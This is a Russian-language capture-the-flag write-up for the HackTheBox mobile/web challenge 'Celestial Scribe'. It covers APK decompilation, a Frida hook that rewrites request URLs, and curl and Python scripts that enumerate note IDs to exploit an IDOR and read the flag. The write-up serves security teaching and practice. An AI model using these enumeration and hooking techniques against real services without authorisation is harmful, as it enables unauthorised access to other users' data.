# HTB Celestial Scribe — Server-Side IDOR via Numeric Note IDs

**Категория:** Mobile / Web API (Broken Access Control)
**Платформа:** Android (Java) + Node.js сервер
**Сложность:** Medium
**Флаг:** `HTB{Ju5t_T4lk_T0_4Dm1N_frfr}`

## Описание задачи

Celestial Scribe — Android приложение для безопасного хранения заметок с облачной синхронизацией. Пользователь регистрируется, создаёт заметки, которые хранятся на сервере. Приложение обещает "полную приватность". Задача — получить доступ к защищённой заметке с флагом.

## Первоначальный анализ

### Декомпиляция

Команды декомпиляции:

    jadx -d reports/celestial_scribe/jadx_sources celestial_scribe.apk
    apktool d celestial_scribe.apk -o reports/celestial_scribe/apktool_decoded

### Пакет и активности

- **Package:** `htb.d3vnu11.securenotes`
- **MainActivity** — список заметок
- **LoginActivity** — логин/регистрация
- **NoteActivity** — просмотр заметки
- **EditNoteActivity** — редактирование

Приложение использует cleartext HTTP (не HTTPS) — трафик читается без MITM.

## Обнаружение API endpoints

Модуль `api_endpoint_mapper.py` парсит конкатенации строк в jadx:

    POST /api/auth/register
    POST /api/auth/login
    GET  /api/auth/verify
    GET  /api/notes
    GET  /api/notes/{id}
    POST /api/notes
    DELETE /api/notes/{id}
    GET  /api/notes/{id}/check-permission

## Ключевое наблюдение 1: TOCTOU в клиенте

В `D0/h.smali` (строки 1827-1894) — уязвимость Time-of-Check to Time-of-Use:

    const-wide/16 v1, 0x64
    invoke-static {v1, v2}, Ljava/lang/Thread;->sleep(J)V
    iget-object v3, p0, LD0/h;->b:Ljava/lang/Object;

Логика клиента:
1. `GET /notes/{my_id}/check-permission` — проверка прав
2. `Thread.sleep(100ms)` — окно TOCTOU
3. После сна загрузка заметки через `this.b`

Frida хук подменяет URL на `/notes/flag`:

    Java.perform(function() {
        var s = Java.use("u0.s");
        s.d.implementation = function(url) {
            if (url.indexOf("/notes/") !== -1 && url.indexOf("/check-permission") === -1) {
                var patched = url.replace(/\\/notes\\/[A-Za-z0-9-]+/, "/notes/flag");
                console.log("[TOCTOU] " + url + " => " + patched);
                url = patched;
            }
            return this.d(url);
        };
    });

URL подменяется, но сервер возвращает **404 "Note not found"** — заметки "flag" не существует.

**Вывод:** TOCTOU в клиенте — ложный след. Сервер проверяет права на каждый запрос независимо.

## Ключевое наблюдение 2: IDOR через числовые ID

Тестируем сервер напрямую:

    TOKEN=$(curl -s -X POST http://TARGET:PORT/api/auth/register \\
      -H "Content-Type: application/json" \\
      -d '{"email":"test@test.com","password":"test123"}' \\
      | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")

    for id in flag admin root secret 1 2 test; do
      echo -n "[$id] "
      curl -s "http://TARGET:PORT/api/notes/$id" -H "Authorization: Bearer $TOKEN"
      echo
    done

Результаты:

    [flag]   404 Note not found
    [admin]  404 Note not found
    [root]   404 Note not found
    [secret] 404 Note not found
    [1]      200 {"id":"admin-note-1","title":"Secure System Configuration","content":"HTB{Ju5t_T4lk_T0_4Dm1N_frfr}"}
    [2]      200 {"id":"admin-note-2","title":"Server Maintenance Schedule","content":"Monthly server updates..."}
    [test]   404 Note not found

Заметки с ID `1` и `2` доступны любому авторизованному пользователю — **IDOR**.

## Эксплуатация

### Шаг 1: Регистрация

    import requests

    BASE = "http://TARGET:PORT/api"
    r = requests.post(f"{BASE}/auth/register", json={
        "email": "attacker@test.com",
        "password": "test123"
    })
    token = r.json()["token"]
    headers = {"Authorization": f"Bearer {token}"}

### Шаг 2: Чтение админских заметок

    r = requests.get(f"{BASE}/notes/1", headers=headers)
    print(r.json()["note"]["content"])
    # HTB{Ju5t_T4lk_T0_4Dm1N_frfr}

### Полный эксплоит одной командой

    curl -s -X POST http://TARGET:PORT/api/auth/register \\
      -H "Content-Type: application/json" \\
      -d '{"email":"x@x.com","password":"test123"}' \\
      | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])" \\
      | xargs -I{} curl -s http://TARGET:PORT/api/notes/1 \\
        -H "Authorization: Bearer {}" \\
      | python3 -c "import sys,json; print(json.load(sys.stdin)['note']['content'])"

## Анализ уязвимости

Сервер хранит заметки с двумя типами ID:
- **UUID v4** для пользовательских заметок
- **Числовые строки** (`"1"`, `"2"`) для системных/админских

При `GET /notes/{id}` сервер:
1. Ищет заметку по ID
2. Если ID числовой — **НЕ проверяет ownership** (баг)
3. Если ID UUID — проверяет владельца

### Почему TOCTOU не сработал

- check-permission проверяет права на UUID пользователя — проходит
- GET после сна идёт на подменённый ID — сервер не хранит заметку с таким ID
- Флаг лежит под ID `1`, а не под именем `flag`/`admin`

### Дополнительные тесты

    # Создание заметки с кастомным ID — сервер разрешает
    r = requests.post(f"{BASE}/notes", headers=headers, json={"id":"flag","title":"x","content":"y"})
    # {"success": true, "noteId": "flag"}

    # IDOR на UUID другого пользователя — заблокирован
    r = requests.get(f"{BASE}/notes/{victim_uuid}", headers=headers)
    # 403 Access denied

Сервер защищает UUID-заметки, но игнорирует защиту для числовых ID.

## Инструменты фреймворка

1. **`api_endpoint_mapper.py`** — авто-парсинг конкатенаций строк в jadx
2. **`jwt_secret_cracker.py`** — brute-force JWT секрета (негативный результат — секрет серверный)
3. **Frida hooks** — перехват Intent, URL, TextView для анализа клиентского потока

## Временная шкала

| Время | Действие | Результат |
|-------|----------|-----------|
| 0:00 | Декомпиляция APK | jadx + apktool |
| 0:15 | Обнаружение endpoints | api_endpoint_mapper |
| 0:30 | TOCTOU в D0/h.smali | Найден, ложный след |
| 1:00 | Frida TOCTOU хук | URL патчится, но 404 |
| 1:30 | Прямой curl тест | IDOR на /notes/1 |
| 1:35 | Флаг получен | HTB{Ju5t_T4lk_T0_4Dm1N_frfr} |

## Ключевые инсайты

1. Всегда тестируйте сервер напрямую перед клиентскими атаками — часто дыра серверная.
2. Числовые ID — красный флаг. Если система использует UUID для пользовательских данных, но числовые ID для системных — проверяйте IDOR.
3. TOCTOU в клиенте не равен уязвимости, если сервер проверяет права на каждый запрос.
4. Любую информацию из внешних источников нужно проверять самостоятельно.
5. Frida мощный инструмент, но иногда простой curl даёт результат быстрее.

## Ссылки на стандарты

- OWASP Top 10 2021: A01:2021 — Broken Access Control
- OWASP Mobile Top 10: M7: Client Code Quality
- CWE-639: Authorization Bypass Through User-Controlled Key

---

**Автор:** madcap
**Дата:** 2026-12-07
**Фреймворк:** re-mobile-auto
